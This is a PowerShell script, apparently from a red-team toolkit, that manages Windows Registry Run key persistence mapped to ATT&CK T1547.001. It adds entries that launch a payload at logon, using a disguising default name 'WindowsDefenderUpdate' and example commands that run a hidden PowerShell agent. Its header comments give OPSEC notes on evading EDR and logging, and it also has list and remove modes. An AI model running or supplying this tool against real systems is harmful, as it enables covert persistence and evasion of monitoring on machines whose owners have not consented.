#Requires -Version 5.1
# ATT&CK: T1547.001 - Boot or Logon Autostart Execution: Registry Run Keys
# OPSEC: Triggers 4104 (ScriptBlock logging), 4688 (reg.exe). Registry writes generate
#        event 4657 (registry value modified) if object access auditing is enabled.
#        HKCU Run keys are extremely well-monitored by EDR — consider lower-visibility
#        alternatives (startup folder, WMI subscriptions) in high-security environments.

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

param(
    [Parameter(Mandatory)][ValidateSet("add","list","remove")][string]$Mode,
    [string]$Command  = "",
    [string]$KeyName  = "WindowsDefenderUpdate",
    [ValidateSet("HKCU","HKLM")][string]$Hive = "HKCU",
    [switch]$Help
)

if ($Help) {
    Get-Help $MyInvocation.MyCommand.Path -Detailed
    exit 1
}

<#
.SYNOPSIS
    Registry Run key persistence manager using reg.exe LoLBin. No external tools required.

.DESCRIPTION
    Three modes: add a Run key entry, list all Run key entries, remove by value name.
    HKCU\Run executes for the current user at logon (no admin needed).
    HKLM\Run executes for all users at logon (requires admin).
    Uses reg.exe rather than Set-ItemProperty to avoid PowerShell provider hooks that
    some EDR solutions monitor more aggressively than reg.exe child process activity.

.PARAMETER Mode
    add | list | remove

.PARAMETER Command
    Full path and arguments for the payload (required for 'add').

.PARAMETER KeyName
    Registry value name under the Run key. Default: WindowsDefenderUpdate.

.PARAMETER Hive
    HKCU (current user, no admin) or HKLM (all users, admin required). Default: HKCU.

.EXAMPLE
    # User-level persistence (no admin)
    .\registry_persist.ps1 -Mode add -Command "powershell -w hidden -c C:\Windows\Temp\agent.ps1"

    # System-level persistence (admin required)
    .\registry_persist.ps1 -Mode add -Command "C:\agent.exe" -Hive HKLM -KeyName SvcUpdate

    # List all Run key entries
    .\registry_persist.ps1 -Mode list

    # Remove
    .\registry_persist.ps1 -Mode remove -KeyName WindowsDefenderUpdate
#>

$runKey = "$Hive\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"

switch ($Mode) {

    "add" {
        if ($Command -eq "") {
            Write-Host "[-] -Command is required for 'add' mode." -ForegroundColor Red
            exit 1
        }

        Write-Host "[*] Writing Run key: $runKey\$KeyName" -ForegroundColor Cyan
        Write-Host "    Value: $Command" -ForegroundColor White

        $result = & reg add $runKey /v $KeyName /t REG_SZ /d "$Command" /f 2>&1
        if ($LASTEXITCODE -eq 0) {
            Write-Host "[+] Run key added: $KeyName" -ForegroundColor Green
            Write-Host "    Fires at next logon$(if ($Hive -eq 'HKLM') { ' for all users' } else { ' for current user' })" -ForegroundColor Green
        } else {
            Write-Host "[-] reg add failed: $result" -ForegroundColor Red
            exit 1
        }
    }

    "list" {
        Write-Host "[*] Run key entries:" -ForegroundColor Cyan
        foreach ($hive in @("HKCU", "HKLM")) {
            $key = "$hive\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
            Write-Host "  [$key]" -ForegroundColor Yellow
            $out = & reg query $key 2>$null
            if ($LASTEXITCODE -eq 0) {
                $out | Where-Object { $_ -match '\S' -and $_ -notmatch '^HKEY' } |
                    ForEach-Object { Write-Host "    $_" -ForegroundColor White }
            } else {
                Write-Host "    (empty or inaccessible)" -ForegroundColor White
            }

            # Also check RunOnce
            $onceKey = "$hive\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"
            $onceOut = & reg query $onceKey 2>$null
            if ($LASTEXITCODE -eq 0 -and ($onceOut | Where-Object { $_ -notmatch '^HKEY' -and $_ -match '\S' })) {
                Write-Host "  [$onceKey]" -ForegroundColor Yellow
                $onceOut | Where-Object { $_ -match '\S' -and $_ -notmatch '^HKEY' } |
                    ForEach-Object { Write-Host "    $_" -ForegroundColor White }
            }
        }
    }

    "remove" {
        Write-Host "[*] Removing Run key: $runKey\$KeyName" -ForegroundColor Cyan
        $result = & reg delete $runKey /v $KeyName /f 2>&1
        if ($LASTEXITCODE -eq 0) {
            Write-Host "[+] Removed: $KeyName" -ForegroundColor Green
        } else {
            Write-Host "[-] reg delete failed: $result" -ForegroundColor Red
            exit 1
        }
    }
}
